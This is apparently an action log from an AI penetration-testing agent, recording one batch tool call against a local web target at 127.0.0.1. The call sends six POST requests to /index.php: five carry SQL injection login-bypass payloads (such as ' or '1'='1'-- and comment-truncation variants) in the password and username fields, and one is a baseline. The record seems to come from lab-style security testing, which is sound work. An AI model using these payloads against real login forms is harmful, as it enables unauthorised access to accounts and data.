# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 批量测试5个SQLi payload完成子任务要求

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 6 POST requests with various SQLi payloads on password/username fields","directly_call_identifier":"sqli_comment_truncation_test","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32859","body":"\u003c|TOOL_PARAM_body_MjBv|\u003e\nusername=admin\u0026password=test%27+or+%271%27%3D%271%27--+\nusername=admin\u0026password=test%27+or+%271%27%3D%271%27%2F*\nusername=admin\u0026password=test%27--+\nusername=admin\u0026password=test%27+%3B+--+\nusername=admin%27--%2B\u0026password=test\nusername=admin\u0026password=wrongpass\n\u003c|TOOL_PARAM_body_END_MjBv|\u003e","concurrent":5,"content-type":"application/x-www-form-urlencoded","delay-seconds":0,"https":"auto","max-body-size":4096,"method":"POST","paths":"\u003c|TOOL_PARAM_paths_MjBv|\u003e\n/index.php\n/index.php\n/index.php\n/index.php\n/index.php\n/index.php\n\u003c|TOOL_PARAM_paths_END_MjBv|\u003e","redirect-times":0,"timeout":10},"human_readable_thought":"批量测试5个SQLi payload完成子任务要求","next_movements":[{"content":"测试password字段5个注释截断payload+1基线","id":"sqli_comment_payloads","op":"add"}],"server_name":""}
```

